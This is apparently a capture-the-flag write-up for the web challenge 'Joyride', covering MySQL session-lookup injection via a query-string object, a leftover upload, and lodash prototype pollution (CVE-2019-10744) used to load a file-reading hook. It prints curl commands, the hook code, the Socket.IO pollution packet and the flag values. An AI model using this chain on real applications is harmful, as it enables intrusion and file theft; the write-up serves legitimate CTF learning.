---
title: "Joyride"
ctf: "0xV01D CTF 2026 Qualifiers"
date: 2026-12-31
category: web
flag_format: "0xV01D{...}"
author: "0xpoisonous"
team: "mast3rm1nds"
flag: "0xV01D{78036d2d562f5b7dc55bbdc979316efca4e92dfccb60bec3}"
flag_2: "0xV01D{aafeafed4745c09010dcadcc0c555faeb6f175a913f9b223}"
---

# Joyride — FundScope

**0xV01D CTF 2026 Qualifiers · Web**
Team **mast3rm1nds** · write-up by **0xpoisonous**

**Flag 1:** `0xV01D{78036d2d562f5b7dc55bbdc979316efca4e92dfccb60bec3}`
**Flag 2:** `0xV01D{aafeafed4745c09010dcadcc0c555faeb6f175a913f9b223}`

Both flags were submitted on the same instance, `inst_dc2495b214d2cf759dc61909`, and accepted.

## Summary

FundScope is a small portfolio console with no working login. The API is protected by an `apiToken` value and the instance has three bugs that chain together:

1. A query-string object used as `apiToken` makes the MySQL session lookup match the newest session. The resulting admin session exposes flag 1 in a holding note.
2. The upload handler writes the file and then leaves through an error path before its cleanup line. The uploaded `.hook.js` stays in `/app/.tmp/uploads/`.
3. Socket.IO's `subscribe` handler merges attacker JSON with lodash 4.17.11 `defaultsDeep` (CVE-2019-10744), so `constructor.prototype.tenant` becomes an inherited property. The next database call sees `opts.tenant` and `require()`s our uploaded hook. The hook throws `/flag.txt` into the Express 500 response.

The upload must happen before the prototype pollution. After pollution every API call tries to require the hook, so a missed path needs a fresh instance.

## 1. Recon

The landing page is a fake login screen. The client's Sign in handler is just:

```js
location.href = "/logout?reason=sso";
```

The real API uses `X-Api-Token` or the `apiToken` query parameter. Reading `/assets/app.js` gives the four routes used by the console:

- `GET /api/holdings`
- `GET /api/dashboard/jobs`
- `GET /api/admin/models` (optional `tenant`)
- `POST /api/import/upload` (multipart field `files`)

The same bundle opens Socket.IO and emits `subscribe` with `{channel: "portfolio", interval: 5000}`.

The server source was later recovered through the uploaded hook. The excerpts below are from [server.js](server.js), the leaked `/app/server.js`.

## 2. Flag 1 — an object in the session lookup

The token check is at `server.js`:295–317:

```js
const token =
  req.get('X-Api-Token') !== undefined
    ? req.get('X-Api-Token')
    : req.query.apiToken;
...
const rows = await Db.query(
  'SELECT * FROM sessions WHERE token = ? ORDER BY created_at DESC LIMIT 1',
  [token]
);
```

With Express's extended query parser, this request makes `apiToken` an object:

```bash
BASE='https://<instance>.web.voidteamjo.com'
AUTH='apiToken%5Buser%5D=x'
curl -s "$BASE/api/holdings?$AUTH"
```

mysqljs escapes a plain object as a `key = value` fragment rather than as a quoted string. The query that is actually executed becomes:

```sql
SELECT * FROM sessions
WHERE token = `user` = 'x'
ORDER BY created_at DESC LIMIT 1
```

MySQL evaluates `=` left to right, so the condition is `(token = user) = 'x'`. The token and user columns do not match, which gives `0`; in the numeric comparison `'x'` is also converted to `0`. The condition is true and the `ORDER BY ... LIMIT 1` returns the newest session.

The response starts with `"user":"admin@brightwater"` and contains the admin holdings. The third row is the internal holding:

```json
{
  "account": "7741020",
  "symbol": "INT",
  "name": "Internal settlement account",
  "qty": 1,
  "note": "0xV01D{78036d2d562f5b7dc55bbdc979316efca4e92dfccb60bec3}"
}
```

That note is flag 1.

## 3. Flag 2, step 1 — leave a hook on disk

The models route accepts a `tenant` parameter. Asking for a missing one returns a useful 500:

```text
Cannot find module '/app/sql/hooks/default.hook.js'
...
at Object.query (/app/server.js:42:7)
```

`Db.query` is:

```js
query(sql, params, opts) {
  opts = opts || {};
  if (opts.tenant) {
    require(path.resolve(HOOKS_DIR, opts.tenant + '.hook.js'));
  }
  ...
}
```

The models route only permits `tenant` values matching `/^[a-z0-9]{1,16}$/`, so traversal cannot be passed there. The upload handler is the way to put a file into the hooks' reach.

`/api/import/upload` reads the multipart field `files`, builds `path.join('/app/.tmp/uploads', path.basename(f.name))` and writes it with the exclusive flag `wx`. The rest of the handler is the bug:

```js
fs.writeFileSync(dest, f.data, { flag: 'wx' });

refreshUpstreamToken(req.session); // always throws
return res.json({ ok: true });     // unreachable

fs.unlinkSync(dest);               // cleanup — never runs
```

`refreshUpstreamToken` always throws an error with `code === 'UPSTREAM_EXPIRED'`. The catch block turns that into a 302 to `/logout?reason=expired` and returns before the `unlinkSync` line. The upload response looks like a logout, but the file is still on disk.

A first upload gives `302 Location: /logout?reason=expired`. Uploading the same filename again gives an `EEXIST` error that includes the destination path, `/app/.tmp/uploads/test.csv` — a useful confirmation of the directory.

The hook uploaded for the accepted run was [flag2.hook.js](flag2.hook.js), with the filename `f2x.hook.js` on the instance:

```js
const fs = require('fs');
let o = {};
for (const f of ['/flag.txt', '/flag', '/flag2.txt', '/app/flag.txt', '/app/flag2.txt']) {
  try { o[f] = fs.readFileSync(f, 'utf8'); } catch {}
}
try {
  o.dbfiles = fs.readdirSync('/app/db');
  o.schema = fs.readFileSync('/app/db/01-schema.sql', 'utf8');
} catch {}
throw new Error('WIN ' + JSON.stringify(o));
```

Upload it with:

```bash
curl -i -s -X POST "$BASE/api/import/upload?$AUTH"   -F 'files=@f2x.hook.js'
```

## 4. Flag 2, step 2 — set `Object.prototype.tenant` over Socket.IO

The Socket.IO handler in `server.js`:398–405 is:

```js
const DEFAULTS = { channel: 'portfolio', interval: 5000 };
io.on('connection', (socket) => {
  socket.on('subscribe', (payload) => {
    const merged = _.defaultsDeep({}, payload, DEFAULTS);
    socket.emit('subscribed', { channel: merged.channel });
  });
});
```

lodash 4.17.11 is vulnerable to prototype pollution through the `constructor.prototype` path. Send one Socket.IO `subscribe` event with:

```json
{"channel":"portfolio","constructor":{"prototype":{"tenant":"../../.tmp/uploads/f2x"}}}
```

On the wire with Engine.IO v4, the full Socket.IO packet after the handshake is:

```text
42["subscribe",{"channel":"portfolio","constructor":{"prototype":{"tenant":"../../.tmp/uploads/f2x"}}}]
```

`defaultsDeep` merges `constructor.prototype` into `Object.prototype`, so every plain object now has the inherited `tenant` property. Send this after the upload. Every API request goes through the auth middleware's `Db.query(sql, [token])` call, which has no third argument; `opts = opts || {}` is a fresh object and `opts.tenant` now reads our value.

The require path resolves as:

```text
path.resolve('/app/sql/hooks', '../../.tmp/uploads/f2x' + '.hook.js')
= /app/.tmp/uploads/f2x.hook.js
```

So the next authenticated request, for example `GET /api/holdings?$AUTH`, executes the uploaded module. The module throws, and the Express error handler returns `err.message` and the stack in the 500 JSON:

```text
message: WIN {"/flag.txt":"0xV01D{aafeafed4745c09010dcadcc0c555faeb6f175a913f9b223}\n", ...}
...
at Object.<anonymous> (/app/.tmp/uploads/f2x.hook.js:1:274)
at Object.query (/app/server.js:42:7)
at /app/server.js:305:27
```

The raw response is saved as [flag2-leak.json](flag2-leak.json). Reading the `/flag.txt` field inside the `message` gives flag 2.

After this point `/api/*` returns 500 because the auth query again tries to require the hook. That is expected. The `tenant` property cannot be overwritten with another `defaultsDeep` call, so get the path right the first time, or start a fresh instance.

## 5. Reproducing the run

[solve.mjs](solve.mjs) performs the full chain on Node 22+: it gets flag 1, uploads a uniquely named hook, speaks the Socket.IO handshake (`0` → `40` → `42`), sends the prototype-pollution event, triggers the auth query, and extracts flag 2 from the 500 JSON.

```bash
node solve.mjs https://<instance>.web.voidteamjo.com
```

Order matters: flag 1 lookup → upload → one pollution event → trigger request. Restarting the instance rotates both flags and clears parts, so submit both flags from the same instance. Both values above are from the accepted instance.

## Evidence files

- [server.js](server.js) — leaked `/app/server.js`
- [flag2.hook.js](flag2.hook.js) — the hook from the accepted run
- [flag2-leak.json](flag2-leak.json) — raw 500 response containing flag 2
- [solve.mjs](solve.mjs) — end-to-end exploit
